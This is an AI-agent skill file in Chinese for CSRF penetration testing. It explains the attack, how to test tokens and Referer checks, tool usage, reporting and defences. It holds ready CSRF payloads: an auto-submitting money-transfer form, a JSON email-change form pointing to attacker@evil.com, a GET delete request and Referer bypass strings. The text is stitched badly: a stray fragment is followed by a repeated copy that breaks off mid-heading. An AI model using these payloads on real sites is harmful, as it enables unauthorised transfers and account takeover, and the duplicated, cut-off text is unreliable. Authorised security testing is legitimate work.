---
name: c04-434
description: "专注于识别和验证跨站请求伪造漏洞，通过分析敏感操作接口是否存在有效防护机制，检测CSRF Token的有无、可预测性及校验逻辑缺陷，评估Referer验证与SameSite Cookie策略的绕过可能性，并构造多种利用场景的攻击原型，为安全加固提供实证依据。"
---

# csrf 测试

# CSRF跨站请求伪造测试

## 概述

CSRF（Cross-Site Request Forgery）是一种利用用户已登录状态进行未授权操作的攻击方式。本技能提供CSRF漏洞的检测、利用和防护方法。

## 漏洞原理

- 攻击者诱导用户访问恶意页面
- 恶意页面自动发送请求到目标网站
- 浏览器自动携带用户的认证信息（Cookie、Session）
- 目标网站误认为是用户合法操作

## 测试方法

### 1. 识别敏感操作

- 密码修改
- 邮箱修改
- 转账操作
- 权限变更
- 数据删除
- 状态更新

### 2. 检测CSRF Token

**检查是否有Token保护：**
```html
<!-- 有Token保护 -->
<form method="POST" action="/change-password">
  <input type="hidden" name="csrf_token" value="abc123">
  <input type="password" name="new_password">
</form>

<!-- 无Token保护 - 存在CSRF风险 -->
<form method="POST" action="/change-email">
  <input type="email" name="new_email">
</form>
```

### 3. 验证Token有效性

**测试Token是否可预测：**
- Token是否基于时间戳
- Token是否基于用户ID
- Token是否可重复使用
- Token是否在多个请求间共享

### 4. 检查Referer验证

**测试Referer检查是否可绕过：**
```javascript
// 正常请求
Referer: https://target.com/change-password

// 测试绕过
Referer: https://target.com.evil.com
Referer: https://evil.com/?target.com
Referer: (空)
```

## 利用技术

### 基础CSRF攻击

**HTML表单自动提交：**
```html
<form action="https://target.com/api/transfer" method="POST" id="csrf">
  <input type="hidden" name="to" value="attacker_account">
  <input type="hidden" name="amount" value="10000">
</form>
<script>document.getElementById('csrf').submit();</script>
```

### JSON CSRF

**绕过Content-Type检查：**
```html
<!-- 使用form表单提交JSON -->
<form action="https://target.com/api/update" method="POST" enctype="text/plain">
  <input name='{"email":"attacker@evil.com","ignore":"' value='"}'>
</form>
<script>document.forms[0].submit();</script>
```

### GET请求CSRF

**利用GET请求进行攻击：**
```html
<img src="https://target.com/api/delete?id=123">
```

## 绕过技术

### Token绕过

**如果Token在Cookie中：**
```javascript
// 如果Token同时存在于Cookie和表单中
// 可以尝试只提交Cookie中的Token
fetch('https://target.com/api/action', {
  method: 'POST',
  credentials: 'include',
  body: 'action=delete&id=123'
  // 不包含csrf_token参数，依赖Cookie
});
```

### SameSite Cookie绕过

**利用子域名：**
- 如果SameSite=Lax，GET请求仍可携带Cookie
- 利用子域名进行攻击

### 双重提交Cookie

**绕过Token验证：**
```html
<!-- 如果Token在Cookie中，且验证逻辑有缺陷 -->
<form action="https://target.com/api/action" method="POST">
  <input type="hidden" name="csrf_token" value="">
  <script>
    // 从Cookie中读取Token
    document.cookie.split(';').forEach(c => {
      if(c.trim().startsWith('csrf_token=')) {
        document.querySelector('input[name="csrf_token"]').value = 
          c.split('=')[1];
      }
    });
  </script>
</form>
```

## 工具使用

### Burp Suite

**使用CSRF PoC生成器：**
1. 拦截目标请求
2. 右键 → Engagement tools → Generate CSRF PoC
3. 测试生成的PoC

### OWASP ZAP

```bash
# 使用ZAP进行CSRF扫描
zap-cli quick-scan --self-contained --start-options '-config api.disablekey=true' http://target.com
```

## 验证和报告

### 验证步骤

1. 确认目标操作没有CSRF Token保护
2. 构造恶意请求并验证可执行
3. 评估影响（数据泄露、权限提升、资金损失等）
4. 记录完整的POC

### 报告要点

- 漏洞位置和受影响的操作
- 攻击场景和影响范围
- 完整的利用步骤和PoC
- 修复建议（CSRF Token、SameSite Cookie、Referer验证等）

## 防护措施

### 推荐方案

1. **CSRF Token**
   - 每个表单包含唯一Token
   - Token存储在Session中
   - 验证Token有效性

2. **SameSite Cookie**
   ```javascript
   Set-Cookie: session=abc123; SameSite=Strict; Secure
   ```

3. **双重提交Cookie**
   - Token同时存在于Cookie和表单
   - 验证两者是否匹配

4. **Referer验证**
   - 验证Referer是否为同源
   - 注意空Referer的处理

## 注意事项

- 仅在授权测试环境中进行
- 避免对用户账户造成实际影响
- 记录所有测试步骤
- 考虑不同浏览器的行为差异27:T114e,
# CSRF跨站请求伪造测试

## 概述

CSRF（Cross-Site Request Forgery）是一种利用用户已登录状态进行未授权操作的攻击方式。本技能提供CSRF漏洞的检测、利用和防护方法。

## 漏洞原理

- 攻击者诱导用户访问恶意页面
- 恶意页面自动发送请求到目标网站
- 浏览器自动携带用户的认证信息（Cookie、Session）
- 目标网站误认为是用户合法操作

## 测试方法

### 1. 识别敏感操作

- 密码修改
- 邮箱修改
- 转账操作
- 权限变更
- 数据删除
- 状态更新

### 2. 检测CSRF Token

**检查是否有Token保护：**
```html
<!-- 有Token保护 -->
<form method="POST" action="/change-password">
  <input type="hidden" name="csrf_token" value="abc123">
  <input type="password" name="new_password">
</form>

<!-- 无Token保护 - 存在CSRF风险 -->
<form method="POST" action="/change-email">
  <input type="email" name="new_email">
</form>
```

### 3. 验证Token有效性

**测试Token是否可预测：**
- Token是否基于时间戳
- Token是否基于用户ID
- Token是否可重复使用
- Token是否在多个请求间共享

### 4. 检查Referer验证

**测试Referer检查是否可绕过：**
```javascript
// 正常请求
Referer: https://target.com/change-password

// 测试绕过
Referer: https://target.com.evil.com
Referer: https://evil.com/?target.com
Referer: (空)
```

## 利用技术

### 基础CSRF攻击

**HTML表单自动提交：**
```html
<form action="https://target.com/api/transfer" method="POST" id="csrf">
  <input type="hidden" name="to" value="attacker_account">
  <input type="hidden" name="amount" value="10000">
</form>
<script>document.getElementById('csrf').submit();</script>
```

### JS

---

> 来源：本技能原收录于 Dure AI HUB（https://www.dure.me），原来源仓库 `Ed1s0nZ/CyberStrikeAI`（原技能名 `csrf-testing`）已无法访问（2026-12-26 核实 GitHub 返回 404），故聚合托管于本仓库以保持安装可用。版权与许可证以原仓库/原作者为准；如权利人要求删除，请联系 support@dure.me，将立即移除。
